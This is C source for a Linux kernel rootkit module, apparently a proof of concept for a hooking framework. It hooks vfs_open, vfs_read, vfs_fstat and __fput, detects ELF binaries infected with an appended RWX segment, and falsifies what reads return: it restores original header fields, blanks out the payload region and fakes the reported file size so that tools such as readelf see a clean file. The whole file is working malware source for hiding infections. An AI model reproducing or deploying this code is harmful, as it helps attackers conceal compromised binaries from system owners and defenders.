#define pr_fmt(fmt) "[RK] " fmt "\n"

#include "linux/minmax.h"
#include <linux/elf.h>
#include <linux/file.h>
#include <linux/fs.h>
#include <linux/init.h>
#include <linux/printk.h>
#include <linux/statfs.h>

// Disable printing [RK] messages.
// Commenting this out (therefore enabling printk) is quite helpful for debugging,
// but adds ~1 KiB to the rootkit .o
#define _printk(...)

#include "hook.h"

// NOTE: Because of lack of time this rootkit does not fully spoof all possible reads to infected
// binaries. It serves more as a proof of concept that our hooking framework works well
// with this form of rootkit and that fooling readelf/xxd is possible (while still allowing proper
// execution of infected binaries).
// This implementation notably lacks:
// - Spoofing lseek
// - Spoofing mmap
// - Spoofing stat-like syscalls that don't take in an fd (stat,lstat,fstatat)
// - Properly handling writes to infected binaries
// - Spoofing re-infected binaries
// - ...

struct infected_elf {
    size_t orig_size;
    size_t orig_phoff;
    size_t orig_phnum;
    size_t orig_entry;
};

static DEFINE_XARRAY(infected_files);

void query_infected(struct file* file)
{
    if (!S_ISREG(file->f_inode->i_mode) && !S_ISLNK(file->f_inode->i_mode))
        return;

    if (file->f_mode & FMODE_WRITE)
        return;

    // Don't mess with /sys and /dev, since they don't contain proper files
    const char* fs_name = file->f_path.mnt->mnt_sb->s_type->name;
    if (strcmp(fs_name, "sysfs") == 0 || strcmp(fs_name, "devtmpfs") == 0)
        return;

    // Query size and check if there is actually a chance to find an Elf header.
    // Also serves as an early check to filter out any files that have no size.
    loff_t size = vfs_llseek(file, 0, SEEK_END);
    if (size < 0 || size < sizeof(Elf64_Ehdr))
        goto ret;

    Elf64_Ehdr ehdr = {};
    loff_t pos = 0;
    if (!(file->f_mode & FMODE_READ) || !file->f_op->read_iter || file->f_op->read) {
        // Cannot __kernel_read, so don't even try to avoid having warns on dmesg
        goto ret;
    }
    __kernel_read(file, &ehdr, sizeof(ehdr), &pos);
    if (ehdr.e_ident[EI_MAG0] != ELFMAG0 || ehdr.e_ident[EI_MAG1] != ELFMAG1 ||
        ehdr.e_ident[EI_MAG2] != ELFMAG2 || ehdr.e_ident[EI_MAG3] != ELFMAG3)
        goto ret;

    // For now only check for initially-infected binaries,
    // since those are way more suspicous than re-infected binaries

    // Initially infected binaries have phdrs at the end
    if (ehdr.e_phoff + ehdr.e_phentsize * ehdr.e_phnum != size)
        goto ret;

    if (ehdr.e_phnum <= 2)
        goto ret;

    // Find the first PT_LOAD and the RWX PT_LOAD
    size_t orig_phnum = ehdr.e_phnum - 2;
    size_t orig_size = SIZE_MAX;
    size_t first_x_load_idx = SIZE_MAX;
    Elf64_Phdr first_x_load = {
        .p_type = U32_MAX,
    };
    for (size_t i = 0; i < ehdr.e_phnum; i++) {
        Elf64_Phdr phdr = {};
        loff_t off = ehdr.e_phoff + i * ehdr.e_phentsize;
        __kernel_read(file, &phdr, sizeof(phdr), &off);
        if (phdr.p_type == PT_LOAD && (phdr.p_flags & PF_X) && first_x_load_idx == SIZE_MAX &&
            i < orig_phnum) {
            first_x_load_idx = i;
            first_x_load = phdr;
        }

        if (phdr.p_type == PT_LOAD && phdr.p_flags == (PF_R | PF_W | PF_X)) {
            orig_size = phdr.p_offset;
            break;
        }
    }

    // initially-infected binaries have a RWX PT_LOAD
    if (orig_size == SIZE_MAX)
        goto ret;

    // Doesn't have an original X PT_LOAD?
    if (first_x_load_idx == SIZE_MAX)
        goto ret;

    // phoff cannot be after the elf header for initially-infected binaries
    if (ehdr.e_phoff == ehdr.e_ehsize)
        goto ret;

    // Original phdrs are normally after the section header
    // Sanity check that these are actually the phdrs.
    Elf64_Phdr maybe_first_orig_x_load = {};
    loff_t off = ehdr.e_ehsize + first_x_load_idx * ehdr.e_phentsize;
    __kernel_read(file, &maybe_first_orig_x_load, sizeof(maybe_first_orig_x_load), &off);
    if (__builtin_memcmp(&first_x_load, &maybe_first_orig_x_load, sizeof(Elf64_Phdr)) != 0)
        goto ret;
    size_t orig_phoff = ehdr.e_ehsize;

    struct infected_elf* inf_elf = kzalloc(sizeof(struct infected_elf), GFP_KERNEL);
    inf_elf->orig_size = orig_size;
    inf_elf->orig_phoff = orig_phoff;
    inf_elf->orig_phnum = orig_phnum;
    // We cannot know for certain where the original entry is.
    // Guess the start of the executable PT_LOAD and hope that no one notices
    inf_elf->orig_entry = first_x_load.p_vaddr;
    pr_info("Opened infected %s size=%zx,phoff=%zx,phnum=%zx", file->f_path.dentry->d_name.name,
            inf_elf->orig_size, inf_elf->orig_phoff, inf_elf->orig_phnum);

    xa_store(&infected_files, (unsigned long)file, inf_elf, GFP_KERNEL);
ret:
    vfs_llseek(file, 0, SEEK_SET);
}

RKH_FUN_CB_DEFINE2(vfs_open, int, const struct path*, path, struct file*, file)
{
    int ret = RKH_FUN_CALL_ORIG(vfs_open, path, file);
    if (ret != 0)
        return ret;
    query_infected(file);
    return ret;
}

RKH_FUN_CB_DEFINE4(vfs_read, ssize_t, struct file*, file, char __user*, buf, size_t, count, loff_t*,
                   pos)
{
    loff_t p = pos ? *pos : 0;
    ssize_t len = RKH_FUN_CALL_ORIG(vfs_read, file, buf, count, pos);
    if (len < 0)
        return len;
    struct infected_elf* inf_elf = xa_load(&infected_files, (unsigned long)file);
    if (!inf_elf)
        return len;

    if (p + len >= inf_elf->orig_size) {
        if (p >= inf_elf->orig_size)
            return 0;
        // read extends into the infected area, zero it out in the buf
        size_t end_buf_off = inf_elf->orig_size - p;
        size_t end_buf_size = len - end_buf_off;
        while (end_buf_size != 0) {
            char chunk[256] = {};
            size_t n = min(sizeof(chunk), end_buf_size);
            if (copy_to_user(buf + end_buf_off, chunk, n))
                return -EFAULT;
            end_buf_off += n;
            end_buf_size -= n;
        }
        *pos = inf_elf->orig_size;
        len = inf_elf->orig_size - p;
    }

    // Overwrite any part of phoff inside the buffer
    size_t phoff_off = offsetof(Elf64_Ehdr, e_phoff);
    for (size_t i = 0; i < sizeof(Elf64_Off); i++) {
        uint8_t byte = (inf_elf->orig_phoff >> i * 8) & 0xff;
        if (p <= phoff_off + i && p + len > phoff_off + i) {
            if (copy_to_user(buf + ((phoff_off + i) - p), &byte, 1))
                return -EFAULT;
        }
    }

    // Overwrite any part of phnum inside the buffer
    size_t phnum_off = offsetof(Elf64_Ehdr, e_phnum);
    for (size_t i = 0; i < sizeof(Elf64_Half); i++) {
        uint8_t byte = (inf_elf->orig_phnum >> i * 8) & 0xff;
        if (p <= phnum_off + i && p + len > phnum_off + i) {
            if (copy_to_user(buf + ((phnum_off + i) - p), &byte, 1))
                return -EFAULT;
        }
    }

    // Overwrite any part of e_entry inside the buffer
    size_t entry_off = offsetof(Elf64_Ehdr, e_entry);
    for (size_t i = 0; i < sizeof(Elf64_Addr); i++) {
        uint8_t byte = (inf_elf->orig_entry >> i * 8) & 0xff;
        if (p <= entry_off + i && p + len > entry_off + i) {
            if (copy_to_user(buf + ((entry_off + i) - p), &byte, 1))
                return -EFAULT;
        }
    }

    return len;
}

RKH_FUN_CB_DEFINE2(vfs_fstat, int, int, fd, struct kstat*, st)
{
    int ret = RKH_FUN_CALL_ORIG(vfs_fstat, fd, st);
    if (ret)
        return ret;
    struct file* file = fd_file(fdget_raw(fd));
    struct infected_elf* inf_elf = file ? xa_load(&infected_files, (unsigned long)file) : NULL;
    if (inf_elf)
        st->size = inf_elf->orig_size;
    return 0;
}

RKH_FUN_CB_DEFINE1(__fput, void, struct file*, file)
{
    struct infected_elf* inf_elf = xa_load(&infected_files, (unsigned long)file);
    if (inf_elf) {
        pr_info("fput %s", file->f_path.dentry->d_name.name);
        void* elem = xa_erase(&infected_files, (unsigned long)file);
        if (elem)
            kfree(elem);
    }
    RKH_FUN_CALL_ORIG(__fput, file);
}

static struct rk_hook vfs_open_hook = {
    .target = "vfs_open",
    .cb = RKH_FUN_CB(vfs_open),
};

static struct rk_hook vfs_read_hook = {
    .target = "vfs_read",
    .cb = RKH_FUN_CB(vfs_read),
};

static struct rk_hook vfs_fstat_hook = {
    .target = "vfs_fstat",
    .cb = RKH_FUN_CB(vfs_fstat),
};

static struct rk_hook fput_hook = {
    .target = "__fput",
    .cb = RKH_FUN_CB(__fput),
};

int __init rootkit_entry(void)
{
    rkh_init();
    rkh_register_hook(&vfs_open_hook);
    rkh_register_hook(&vfs_read_hook);
    rkh_register_hook(&vfs_fstat_hook);
    rkh_register_hook(&fput_hook);
    return 0;
}

device_initcall(rootkit_entry);
